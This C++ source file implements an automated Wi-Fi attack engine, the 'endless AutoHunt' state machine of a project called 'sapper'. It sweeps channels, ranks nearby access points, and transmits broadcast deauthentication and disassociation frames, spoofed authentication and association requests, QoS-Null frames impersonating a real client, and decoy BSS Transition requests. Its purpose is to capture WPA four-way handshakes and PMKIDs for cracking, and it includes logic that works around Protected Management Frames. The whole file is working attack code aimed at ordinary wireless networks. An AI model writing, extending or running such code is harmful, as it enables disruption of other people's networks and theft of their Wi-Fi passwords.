/**
 * @file hunt_engine.cpp
 * @brief Implementation of the endless-AutoHunt state machine (ADR-0015).
 */
#include "net/hunt_engine.h"

#include <cstring>  // memcpy: copy the target identity into the pull snapshot.

#include "core/deadline.h"       // reached(): the wrap-safe deadline test shared across clock-driven units.
#include "net/cracked_lookup.h"    // CrackedLookup::isCracked — the gate-B target filter (ADR-0061 #28).
#include "net/submitted_lookup.h"  // SubmittedLookup::isSubmitted — the gate-C target filter (ADR-0065 #30).

namespace sapper {
namespace {

/// The collector needs a target at construction; the engine retargets it before the first capture, so
/// this all-zero placeholder is never actually hunted.
constexpr uint8_t kNoTarget[6] = {0, 0, 0, 0, 0, 0};

}  // namespace

HuntEngine::HuntEngine(RadioSniffer& sniffer, ApRegistry& registry, CaptureReadyObserver& observer,
                       const uint8_t* channels, size_t channelCount, const HuntConfig& config,
                       RawTransmitter* transmitter)
    : sniffer_(sniffer),
      registry_(registry),
      observer_(observer),
      transmitter_(transmitter),
      collector_(kNoTarget, 0),
      handshakeConsumer_(collector_),
      hopper_(channels, channelCount, config.dwellMs),
      config_(config) {}

bool HuntEngine::retuneTo(uint8_t channel) {
    if (!sniffer_.setChannel(channel)) return false;  // radio rejected it (e.g. country-restricted).
    parkedChannel_ = channel;
    registry_.setCurrentChannel(channel);  // fallback tracks only a confirmed retune (ADR-0013 #3).
    return true;
}

bool HuntEngine::begin(uint32_t nowMs) {
    hopper_.reset(nowMs);
    const uint8_t channel = hopper_.currentChannel();
    // Aim the router before begin(): the moment the sniffer installs us, onFrame may fire.
    activeSink_.store(&registry_, std::memory_order_release);
    if (!sniffer_.begin(channel, *this)) {
        activeSink_.store(nullptr, std::memory_order_release);
        phase_ = Phase::Idle;
        return false;
    }
    parkedChannel_ = channel;
    registry_.setCurrentChannel(channel);
    phase_ = Phase::Discovering;
    phaseDeadlineMs_ = nowMs + config_.discoverWindowMs;
    return true;
}

void HuntEngine::enterQuiesce(uint32_t nowMs, Resume resume) {
    // Aim the router away so no sink is written across the settle, then wait it out (ADR-0015 #4).
    activeSink_.store(nullptr, std::memory_order_release);
    resume_ = resume;
    quiesceUntilMs_ = nowMs + config_.settleMs;
    phase_ = Phase::Quiescing;
}

void HuntEngine::doEnterDiscovering(uint32_t nowMs) {
    // Reached only with the router aimed away (from a quiesce), so resetting the registry is safe.
    registry_.reset();
    hopper_.reset(nowMs);
    retuneTo(hopper_.currentChannel());  // a rejected first channel leaves the last parked one.
    activeSink_.store(&registry_, std::memory_order_release);
    phase_ = Phase::Discovering;
    phaseDeadlineMs_ = nowMs + config_.discoverWindowMs;
}

void HuntEngine::doStartCapturing(uint32_t nowMs) {
    // Reached only with the router aimed away (from a quiesce), so retargeting the collector is safe.
    // Composite-score selection (ADR-0130 #54, superseding the ADR-0068 binary floor): among the APs not
    // yet attempted this cycle, not hard-filtered, and not in cooldown, pick the maximum-scoring one; on a
    // rejected channel mark it attempted and pick the next best. Deprioritise, never skip (ADR-0068's
    // retained principle): every eligible, uncooled AP is attempted exactly once per cycle regardless of
    // score — the score only orders which goes first — so no targetable handshake is forfeited. The
    // cooldown is the sole skip and it always expires (ADR-0070's retained bounded-re-attempt principle).
    for (;;) {
        int bestIndex = -1;
        int16_t bestScore = 0;
        for (size_t i = 0; i < targetCount_; ++i) {
            if (attemptedThisCycle_[i]) continue;  // this AP already had its turn this enumeration cycle.
            const DiscoveredAp& ap = registry_.at(i);
            // Hard pre-filters + cooldown, orthogonal to the score (ADR-0130): each is a correctness skip
            // removing the candidate outright, never a score term (open ADR-0063, cracked gate B ADR-0061,
            // submitted gate C ADR-0065, exponential-backoff cooldown ADR-0130 #54). Shared with the
            // exhaustion count via isSelectable so the two can never drift (slice-0145).
            if (!isSelectable(ap, nowMs)) continue;
            // Read the client signal fresh from this sweep's registry count (ADR-0128), not a latch: the
            // Sapper accumulates observed clients during the discovery sweep itself, so the count is in hand
            // at selection with no prior-window carry (ADR-0130 divergence from the sibling's lock-time latch).
            const TargetScoreInputs in{
                ap.rssi,
                registry_.clientCount(i) > 0,
                ap.pmfRequired,
                deauthArmed_,
                solicitArmed_,
                qosNullArmed_,
                btmArmed_,
                priorFailures(ap.bssid),
            };
            const int16_t s = scoreTarget(in);
            if (bestIndex < 0 || s > bestScore) {
                bestIndex = static_cast<int>(i);
                bestScore = s;
            }
        }
        if (bestIndex < 0) break;  // no eligible, uncooled, un-attempted candidate remains this cycle.
        const size_t chosen = static_cast<size_t>(bestIndex);
        attemptedThisCycle_[chosen] = true;  // this cycle's turn is spent whether or not the radio accepts it.
        const DiscoveredAp& target = registry_.at(chosen);
        if (retuneTo(target.channel)) {
            collector_.retarget(target.bssid, target.channel);
            // The solicit assoc needs the target SSID; the collector carries it only once a beacon is
            // heard, so copy it from the discovered AP now (app task, under the §4 #11 settle). A hidden
            // network (empty SSID) solicits with an empty SSID element and the AP will not answer:
            // fail-toward-nothing, and a hidden PMKID has no ESSID for the WPA*01 line anyway.
            std::strncpy(capturingSsid_, target.ssid, sizeof(capturingSsid_) - 1);
            capturingSsid_[sizeof(capturingSsid_) - 1] = '\0';
            capturingRssi_ = target.rssi;  // discovery RSSI for the HUD signal bucket (ADR-0116 #5); app task.
            capturingPmfRequired_ = target.pmfRequired;  // suppress deauth on a PMF-Required AP (ADR-0126); app task.
            // Copy one observed client MAC to spoof for QoS-Null stimulation (ADR-0132), app task under the
            // §4 #11 settle — the registry is not written during Capturing, so the MAC is stable. A clientless
            // target has none (nullptr), so QoS-Null no-ops for it (mechanism (3) needs a real client).
            if (const uint8_t* client = registry_.observedClient(chosen)) {
                std::memcpy(capturingClientMac_, client, sizeof(capturingClientMac_));
                capturingHasClient_ = true;
            } else {
                capturingHasClient_ = false;
            }
            activeSink_.store(&handshakeConsumer_, std::memory_order_release);
            phase_ = Phase::Capturing;
            phaseDeadlineMs_ = nowMs + config_.captureWindowMs;
            deauthDueMs_ = nowMs;   // armed: fire the first deauth burst on the first Capturing tick.
            // Reset the post-M1 deauth pause for the new target (ADR-0141): nowMs (immediately elapsed,
            // wrap-correct) means "not paused", never a 0-sentinel; lastInFlightMsgSeq_ = 0 is synchronised
            // with collector_.retarget() having zeroed the counter, so no stale pause or spurious edge carries over.
            pauseDeauthUntil_ = nowMs;
            lastInFlightMsgSeq_ = 0;
            solicitDueMs_ = nowMs;  // armed: fire the first solicit auth on the first Capturing tick.
            solicitAssocPending_ = false;  // no assoc half-way through a burst across a retarget.
            qosNullDueMs_ = nowMs;  // armed: fire the first QoS-Null burst on the first Capturing tick.
            btmInjectedThisTarget_ = false;  // one BTM per target lock (ADR-0134); a fresh lock may fire again.
            btmDueMs_ = nowMs + config_.btmInitialDelayMs;  // the one-shot BTM waits out the initial delay.
            targetsExhausted_ = false;  // a target was selectable, so not exhausted (slice-0145).
            return;
        }
        // Radio rejected this target's channel — never capture off-channel; it is marked attempted, so loop
        // on to the next-best candidate.
    }
    // No capturable target remained this cycle. Distinguish genuine exhaustion (every discovered AP is
    // hard-filtered or cooled) from ordinary end-of-cycle cycling (eligible APs remain but are all marked
    // attemptedThisCycle_): re-scan the pool ignoring the fairness mark via the same isSelectable predicate
    // the loop used. Zero selectable over a non-empty pool is exhaustion — the cosmetic signal the HUD
    // debounces into a "no targets" warning (slice-0145). This read is harmless to repeat each fall-through.
    bool anySelectable = false;
    for (size_t i = 0; i < targetCount_ && !anySelectable; ++i) {
        if (isSelectable(registry_.at(i), nowMs)) anySelectable = true;
    }
    targetsExhausted_ = (targetCount_ > 0 && !anySelectable);
    doEnterDiscovering(nowMs);  // no capturable target remained; sweep afresh (never a spin).
}

void HuntEngine::advanceTarget(uint32_t nowMs) {
    // Re-enter selection: doStartCapturing owns cycle exhaustion (re-discover when nothing targetable
    // remains, ADR-0130 #54). The just-finished target is already marked attemptedThisCycle_ (the fairness
    // guard), so it is not re-selected this cycle; its outcome was recorded before this call.
    doStartCapturing(nowMs);
}

int HuntEngine::indexOfMemory(const uint8_t* bssid) const {
    for (size_t i = 0; i < memoryCount_; ++i) {
        if (std::memcmp(memory_[i].bssid, bssid, 6) == 0) return static_cast<int>(i);
    }
    return -1;
}

bool HuntEngine::cooldownActive(const uint8_t* bssid, uint32_t nowMs) const {
    const int idx = indexOfMemory(bssid);
    if (idx < 0) return false;
    const uint32_t until = memory_[idx].nextEligibleMs;
    if (until == 0) return false;  // 0 = eligible (never set, or cleared by a capture).
    // Still cooling while nowMs has not reached the horizon. The shared wrap-safe `reached()` is correct
    // here because the cooldown is bounded (<= kMaxCooldownMs, far below the uint32 half-period); reuse it
    // rather than re-deriving the signed-difference test (core/deadline.h is the one implementation).
    return !reached(nowMs, until);
}

uint8_t HuntEngine::priorFailures(const uint8_t* bssid) const {
    const int idx = indexOfMemory(bssid);
    return idx < 0 ? 0 : memory_[static_cast<size_t>(idx)].attempts;
}

bool HuntEngine::isSelectable(const DiscoveredAp& ap, uint32_t nowMs) const {
    // The hard pre-filters (orthogonal to the composite score, ADR-0130): open has no WPA 4-way (ADR-0063
    // #29); hidden (empty beacon ESSID) is uncrackable by both backends, which need the ESSID (ADR-0146);
    // cracked (gate B, ADR-0061 #28) or submitted (gate C, ADR-0065 #30) is done; gates B/C are off by
    // default (unset lookup = target every AP). Then the exponential-backoff cooldown (ADR-0130 #54).
    // No attemptedThisCycle_ here — eligibility, not cycle fairness (slice-0145).
    if (ap.isOpen) return false;
    if (ap.ssidHidden) return false;  // confirmed-hidden SSID: uncrackable without an ESSID (ADR-0146). An
                                      // unparseable-SSID beacon is NOT ssidHidden, so a named AP whose first
                                      // beacon was corrupt is still targeted (fail toward capturing).
    if (crackedLookup_ != nullptr && crackedLookup_->isCracked(ap.bssid)) return false;
    if (submittedLookup_ != nullptr && submittedLookup_->isSubmitted(ap.bssid)) return false;
    if (cooldownActive(ap.bssid, nowMs)) return false;
    return true;
}

int HuntEngine::insertMemory(const uint8_t* bssid) {
    size_t slot;
    if (memoryCount_ < kMaxTargetMemoryEntries) {
        slot = memoryCount_++;
    } else {
        // Table full: evict the soonest-eligible entry — the smallest nextEligibleMs, so a capture-cleared
        // (0) or already-expired slot goes before an actively-cooling one. Fail toward attempting: dropping
        // a memory only re-attempts the AP fresh, never misses a capture (best-effort across a millis wrap).
        slot = 0;
        for (size_t i = 1; i < memoryCount_; ++i) {
            if (memory_[i].nextEligibleMs < memory_[slot].nextEligibleMs) slot = i;
        }
    }
    TargetMemory& entry = memory_[slot];
    std::memcpy(entry.bssid, bssid, 6);
    entry.attempts = 0;
    entry.nextEligibleMs = 0;
    return static_cast<int>(slot);
}

void HuntEngine::registerCaptureOutcome(const uint8_t* bssid, bool captured, uint32_t nowMs) {
    int idx = indexOfMemory(bssid);
    if (captured) {
        // A productive AP — a four-way OR a PMKID terminal (ADR-0110): clear its memory so it is treated as
        // fully productive from here (ADR-0130 #54; the PMKID clear is the ADR-0128 constraint at the
        // backoff gate). The now-inert slot (attempts 0, no cooldown) stays — first the eviction scan reclaims.
        if (idx >= 0) {
            memory_[static_cast<size_t>(idx)].attempts = 0;
            memory_[static_cast<size_t>(idx)].nextEligibleMs = 0;
        }
        return;
    }
    // An empty capture window. Track the AP (inserting, evicting the soonest-eligible slot if full), count
    // the miss, and set the exponential cooldown: kBaseCooldownMs doubled per consecutive miss, the shift
    // capped (kCooldownShiftCap) and the result clamped to kMaxCooldownMs.
    if (idx < 0) idx = insertMemory(bssid);
    TargetMemory& entry = memory_[static_cast<size_t>(idx)];
    if (entry.attempts < UINT8_MAX) ++entry.attempts;
    const uint32_t shift = entry.attempts >= 1 ? static_cast<uint32_t>(entry.attempts - 1) : 0u;
    const uint32_t cappedShift = shift < kCooldownShiftCap ? shift : kCooldownShiftCap;
    uint32_t cooldown = kBaseCooldownMs << cappedShift;
    if (cooldown > kMaxCooldownMs) cooldown = kMaxCooldownMs;
    entry.nextEligibleMs = nowMs + cooldown;
    // nextEligibleMs == 0 is the "eligible" sentinel; if nowMs + cooldown wrapped exactly onto 0 (a millis
    // edge), nudge to 1 so a real cooldown is never misread as cleared.
    if (entry.nextEligibleMs == 0) entry.nextEligibleMs = 1;
}

void HuntEngine::tick(uint32_t nowMs) {
    switch (phase_) {
        case Phase::Idle:
            return;

        case Phase::Discovering: {
            if (hopper_.tick(nowMs)) retuneTo(hopper_.currentChannel());
            if (reached(nowMs, phaseDeadlineMs_)) {
                targetCount_ = registry_.count();  // snapshot; the table is append-only past here.
                // A new enumeration cycle: clear the per-sweep attempt marks so every AP gets a fresh turn
                // (ADR-0130 #54). The per-BSSID cooldowns in memory_ persist across cycles by design.
                for (size_t i = 0; i < kMaxDiscoveredAps; ++i) attemptedThisCycle_[i] = false;
                // An empty sweep is "nothing in range", not "everything done": the targetsExhausted signal
                // is scoped to a non-empty pool whose every AP is filtered/cooled (slice-0145). This branch
                // resumes straight to Discovering and never reaches doStartCapturing (the only other writer
                // of the flag), so clear it here or a prior all-filtered cycle's `true` would persist into a
                // zero-AP cycle and keep the HUD warning up. Not cleared in doEnterDiscovering: that runs on
                // every exhausted re-sweep too, which would reset the surface debounce and hide the banner.
                if (targetCount_ == 0) targetsExhausted_ = false;
                // Every phase change clears a sink, so it goes through one settle (ADR-0015 #4).
                enterQuiesce(nowMs, targetCount_ == 0 ? Resume::Discovering : Resume::CaptureFromIndex);
            }
            return;
        }

        case Phase::Capturing: {
            // Two terminal conditions, unified onto the one report path (ADR-0110 #1): a wpa-sec-valid
            // 4-way, or a clientless-PMKID M1. Reporting once and quiescing out of Capturing is itself the
            // double-save guard (a window can never report twice, whichever terminal fired first).
            if (collector_.isWpaSecValid() || collector_.isPmkidValid()) {
                enterQuiesce(nowMs, Resume::ReportThenAdvance);  // captured: stop transmitting, report.
            } else if (reached(nowMs, phaseDeadlineMs_)) {
                enterQuiesce(nowMs, Resume::AdvanceNoReport);
            } else {
                // Still capturing this target: the two armed injectors run in parallel (ADR-0110 #2), each
                // a no-op unless its arm is set and a transmitter is present.
                maybeTransmitDeauth(nowMs);    // force reassociation to draw a 4-way (or a deauth-forced M1).
                maybeTransmitSolicit(nowMs);   // impersonate a station to draw a PMKID M1 with no client.
                maybeTransmitQosNull(nowMs);   // nudge an observed client via PWR_MGT toggling (PMF-exempt).
                maybeTransmitBtm(nowMs);       // steer a PMF-Required AP's clients with one broadcast BTM Request.
            }
            return;
        }

        case Phase::Quiescing: {
            if (!reached(nowMs, quiesceUntilMs_)) return;  // settle not yet elapsed.
            switch (resume_) {
                case Resume::Discovering:
                    doEnterDiscovering(nowMs);
                    return;
                case Resume::CaptureFromIndex:
                    doStartCapturing(nowMs);
                    return;
                case Resume::ReportThenAdvance:
                    // Safe read: the router is aimed away and settled, so no onFrame is mid-ingest.
                    observer_.onCaptureReady(collector_.handshake());
                    registerCaptureOutcome(collector_.handshake().bssid, /*captured=*/true, nowMs);  // rehabilitate (ADR-0130 #54).
                    advanceTarget(nowMs);
                    return;
                case Resume::AdvanceNoReport:
                    registerCaptureOutcome(collector_.handshake().bssid, /*captured=*/false, nowMs);  // an empty window (ADR-0130 #54).
                    advanceTarget(nowMs);
                    return;
            }
            return;
        }
    }
}

void HuntEngine::stop() {
    activeSink_.store(nullptr, std::memory_order_release);
    sniffer_.stop();
    phase_ = Phase::Idle;
}

void HuntEngine::onFrame(const uint8_t* frame, uint16_t len, int8_t rssi) {
    FrameConsumer* sink = activeSink_.load(std::memory_order_acquire);
    if (sink != nullptr) sink->onFrame(frame, len, rssi);
}

const uint8_t* HuntEngine::capturingBssid() const {
    if (phase_ != Phase::Capturing) return nullptr;
    return collector_.handshake().bssid;
}

HuntSnapshot HuntEngine::huntSnapshot() const {
    // Cosmetic, lock-free by design (ADR-0033 #3, §4 #18): the collector is written on the driver task
    // (onFrame → ingest, §4 #10) while this runs on the app task. DO NOT add a lock — it would put
    // contention on the driver-task hot path for a HUD read whose staleness is harmless. Why each field
    // read here is safe without one: `bssid` is written once, at retarget, on the app task under the §4
    // #11 quiesce settle — no driver-task write races it. The presence flags are backed by a small
    // length field written monotonically (0 → set once per frame, never reset until retarget), so a torn
    // read is at worst a one-tick-early/late indicator. `ssid` is re-written by every beacon for the
    // current target *on the driver task*, but the collector publishes it in a single memcpy of a
    // complete value (handshake_collector.cpp), so a concurrent read sees a consistent name, never a
    // transient empty one. Any residual staleness is one tick, gone the next.
    HuntSnapshot snap;
    snap.phase = phase_;
    snap.channel = parkedChannel_;
    snap.discovered = registry_.count();
    snap.targetsExhausted = targetsExhausted_;  // cosmetic (slice-0145); set at the last selection fall-through.
    if (phase_ == Phase::Capturing) {
        const CapturedHandshake& hs = collector_.handshake();
        std::memcpy(snap.bssid, hs.bssid, sizeof(snap.bssid));
        std::memcpy(snap.ssid, hs.ssid, sizeof(snap.ssid));
        snap.ssid[sizeof(snap.ssid) - 1] = '\0';  // defend against a torn/over-long read of the array.
        snap.hasBeacon = hs.hasBeacon();
        snap.hasM1 = hs.has(HandshakeMessage::M1);
        snap.hasM2 = hs.has(HandshakeMessage::M2);
        snap.hasM3 = hs.has(HandshakeMessage::M3);
        snap.hasM4 = hs.has(HandshakeMessage::M4);
        // Coarse target signal (ADR-0116 #5): bucket the discovery RSSI copied at retarget. Unknown for an
        // unset sentinel (no beacon RSSI recorded) so the HUD hides the glyph rather than drawing a guess.
        snap.rssi = capturingRssi_ == kRssiUnset ? RssiLevel::Unknown : rssiBucket(capturingRssi_);
        // Live clientless terminal (ADR-0110 / ADR-0116 #4): whether the held M1 carries a PMKID KDE. The
        // predicate reads the whole M1 through the pure extractPmkidFromEapol, so §4 #8/#47 hold (no new
        // extraction site); best-effort/cosmetic like the rest of the snapshot.
        snap.hasPmkid = collector_.isPmkidValid();
    }
    return snap;
}

void HuntEngine::maybeTransmitDeauth(uint32_t nowMs) {
    if (transmitter_ == nullptr || !deauthArmed_) return;  // no raw-TX path, or deauth disarmed (#16/#5).
    // Post-M1/M3 listen pause (ADR-0141, §4 #58; ports adversary:ADR-0245). The collector bumps a clockless
    // inFlightMsgSeq() whenever it stores an M1 or M3 for the target (driver task, §4 #10); we read it here
    // on the app task (the ADR-0033/§4 #18 lock-free pattern) and, on a change, arm a pause so our burst
    // cannot kick the client in the M1->M2 gap and nullify the four-way the deauth itself induced. The !=
    // edge test tolerates a one-tick-stale torn read (the next tick catches it). Composes with the cadence:
    // deauthDueMs_ is untouched, so the burst spacing resumes once the window elapses.
    const uint32_t seq = collector_.inFlightMsgSeq();
    if (seq != lastInFlightMsgSeq_) {
        lastInFlightMsgSeq_ = seq;
        pauseDeauthUntil_ = nowMs + config_.postM1ListenMs;
    }
    if (!reached(nowMs, pauseDeauthUntil_)) return;  // inside the listen window: let the four-way complete.
    // PMF-aware suppression (ADR-0126): a PMF-Required AP's 802.11w stack drops our unprotected spoofed
    // deauth, so the burst only spends airtime and never forces the reassociation we need. Suppress it here
    // but keep targeting the AP — passive capture runs, and the PMF-exempt PMKID solicit (if armed) is the
    // degraded route (adversary:ADR-0153). The flag is copied off the discovered AP at retarget, read on the
    // app task only, so §4 #8/#10 hold. Not an all-deauth disarm: a non-PMF-Required target still deauths.
    if (capturingPmfRequired_) return;
    if (!reached(nowMs, deauthDueMs_)) return;      // within the cadence gap — let the client reassociate.
    // Reached only from the Capturing branch, so the collector's target IS the parked AP: source and
    // BSSID = capturingBssid(), destination = broadcast (every client of that AP at once, no scanner).
    const uint8_t* bssid = collector_.handshake().bssid;
    transmitDeauthFrame(ManagementSubtype::Deauth, bssid);
    transmitDeauthFrame(ManagementSubtype::Disassoc, bssid);
    deauthDueMs_ = nowMs + config_.deauthIntervalMs;
}

void HuntEngine::transmitDeauthFrame(ManagementSubtype subtype, const uint8_t bssid[6]) {
    uint8_t frame[kDeauthFrameLen];
    const size_t len = buildDeauthFrame(frame, sizeof(frame), subtype, kBroadcastMac, bssid,
                                        DeauthReason::Class3FrameFromNonassoc);
    if (transmitter_->transmit(frame, static_cast<uint16_t>(len))) {
        ++deauthTxOk_;
    } else {
        ++deauthTxFail_;
    }
}

void HuntEngine::maybeTransmitSolicit(uint32_t nowMs) {
    if (transmitter_ == nullptr || !solicitArmed_) return;  // no raw-TX path, or solicit disarmed (#5).
    // Reached only from the Capturing branch, so the collector's target IS the parked AP: addr1 = the AP
    // BSSID, addr2 = our spoofed locally-administered STA (so the PMKID binds to a MAC we own, ADR-0110).
    const uint8_t* bssid = collector_.handshake().bssid;
    const uint8_t* sta = defaultSolicitStaMac();
    uint8_t frame[kSolicitFrameBufLen];

    // Build-then-transmit in two statements, never `transmitSolicitFrame(frame, buildX(frame, ...))`:
    // the builder writes `frame` while another argument reads it, which cppcheck reports as a uninitvar
    // false positive (the nested form's argument-evaluation order). The split matches the deauth/QoS-Null/
    // BTM injectors and keeps the write visibly before the read; do not re-nest it.
    // Phase two: the assoc of an in-flight burst, once the inter-frame gap has elapsed. Sending it arms
    // the next whole burst on the solicit cadence (ADR-0110 #2).
    if (solicitAssocPending_) {
        if (!reached(nowMs, solicitAssocDueMs_)) return;  // within the inter-frame gap.
        const size_t assocLen = buildAssocRequest(frame, sizeof(frame), bssid, sta, capturingSsid_);
        transmitSolicitFrame(frame, static_cast<uint16_t>(assocLen));
        solicitAssocPending_ = false;
        solicitDueMs_ = nowMs + config_.solicitIntervalMs;
        return;
    }
    // Phase one: the open-auth of a new burst, once the cadence is due. Arm the assoc for a gap later.
    if (!reached(nowMs, solicitDueMs_)) return;  // within the cadence gap between bursts.
    const size_t authLen = buildAuthRequest(frame, sizeof(frame), bssid, sta);
    transmitSolicitFrame(frame, static_cast<uint16_t>(authLen));
    solicitAssocDueMs_ = nowMs + config_.solicitInterFrameMs;
    solicitAssocPending_ = true;
}

void HuntEngine::transmitSolicitFrame(const uint8_t* frame, uint16_t len) {
    // A build failure (len 0, e.g. a buffer too small) is a transmit failure, never a silent skip (§3).
    if (len != 0 && transmitter_->transmit(frame, len)) {
        ++solicitTxOk_;
    } else {
        ++solicitTxFail_;
    }
}

void HuntEngine::maybeTransmitQosNull(uint32_t nowMs) {
    // No raw-TX path, QoS-Null disarmed, or no client to impersonate (mechanism (3) needs a real associated
    // client, ADR-0132). NOT gated on capturingPmfRequired_: a QoS-Null is a data frame 802.11w does not
    // protect, so reaching a PMF-Required AP is the whole point — unlike the deauth suppression (ADR-0126).
    if (transmitter_ == nullptr || !qosNullArmed_ || !capturingHasClient_) return;
    if (!reached(nowMs, qosNullDueMs_)) return;  // within the cadence gap between bursts.
    // One burst: qosNullBurstFrames frames back-to-back (no inter-frame sleep, so sub-millisecond inline —
    // the loop must not block, ADR-0093 #41), PWR_MGT alternating 1 (buffer) then 0 (flush) so an even
    // burst leaves the AP flushing, the sequence number incrementing per frame to mimic a live station.
    for (uint8_t i = 0; i < config_.qosNullBurstFrames; ++i) {
        transmitQosNullFrame(/*pwrMgt=*/(i % 2) == 0);
    }
    qosNullDueMs_ = nowMs + config_.qosNullIntervalMs;
}

void HuntEngine::transmitQosNullFrame(bool pwrMgt) {
    // Reached only from the Capturing branch, so the collector's target IS the parked AP: addr1/addr3 = the
    // AP BSSID, addr2 = the observed client MAC copied at retarget (the station we impersonate).
    const uint8_t* bssid = collector_.handshake().bssid;
    uint8_t frame[kQosNullFrameLen];
    const size_t len = buildQosNullFrame(frame, sizeof(frame), bssid, capturingClientMac_, pwrMgt, qosNullSeq_);
    ++qosNullSeq_;  // advance the stream even on a build failure, so a spoofed station never reuses a number.
    // A build failure (len 0) is a transmit failure, never a silent skip (§3).
    if (len != 0 && transmitter_->transmit(frame, static_cast<uint16_t>(len))) {
        ++qosNullTxOk_;
    } else {
        ++qosNullTxFail_;
    }
}

void HuntEngine::maybeTransmitBtm(uint32_t nowMs) {
    // No raw-TX path, BTM disarmed, already fired this lock, or the target is not PMF-Required (ADR-0134).
    // The PMF gate is the INVERSE of deauth's suppression (ADR-0126): BTM fires ONLY on a PMF-Required AP,
    // because on a non-PMF AP the deauth/solicit paths already work and BTM adds nothing. NOT gated on an
    // observed client (unlike QoS-Null): a BTM Request is broadcast, so it reaches every associated client
    // and aims to surface a quiet one (the clientless nudge), covering both the sibling's with-client and
    // clientless cases in one injector.
    if (transmitter_ == nullptr || !btmArmed_ || btmInjectedThisTarget_ || !capturingPmfRequired_) return;
    if (!reached(nowMs, btmDueMs_)) return;  // let passive capture + solicit have the first stretch.
    // One frame per lock, never a burst (the frame is WIDS-visible and its PMF survival is unproven): latch
    // before TX so a TX failure cannot loop, then send exactly once.
    btmInjectedThisTarget_ = true;
    transmitBtmFrame();
}

void HuntEngine::transmitBtmFrame() {
    // Reached only from the Capturing branch, so the collector's target IS the parked AP: source/BSSID =
    // capturingBssid(), destination = broadcast. The candidate BSSID is the target BSSID with its
    // locally-administered bit flipped (byte 0 XOR 0x02), a plausible decoy MAC distinct from the real AP;
    // no decoy BSS backs it (ADR-0134), so a honouring client reassociates to the real AP and gives a 4-way.
    const uint8_t* bssid = collector_.handshake().bssid;
    uint8_t candidate[6];
    std::memcpy(candidate, bssid, sizeof(candidate));
    candidate[0] = static_cast<uint8_t>(candidate[0] ^ 0x02);
    uint8_t frame[kBtmFrameLen];
    const size_t len =
        buildBtmRequestFrame(frame, sizeof(frame), bssid, candidate, parkedChannel_, btmDialogToken_);
    // Advance the dialog token (never 0, which a responding station treats as unset), so a repeat steer on
    // a later lock carries a fresh identifier.
    btmDialogToken_ = btmDialogToken_ == UINT8_MAX ? 1 : static_cast<uint8_t>(btmDialogToken_ + 1);
    // A build failure (len 0) is a transmit failure, never a silent skip (§3).
    if (len != 0 && transmitter_->transmit(frame, static_cast<uint16_t>(len))) {
        ++btmTxOk_;
    } else {
        ++btmTxFail_;
    }
}

}  // namespace sapper
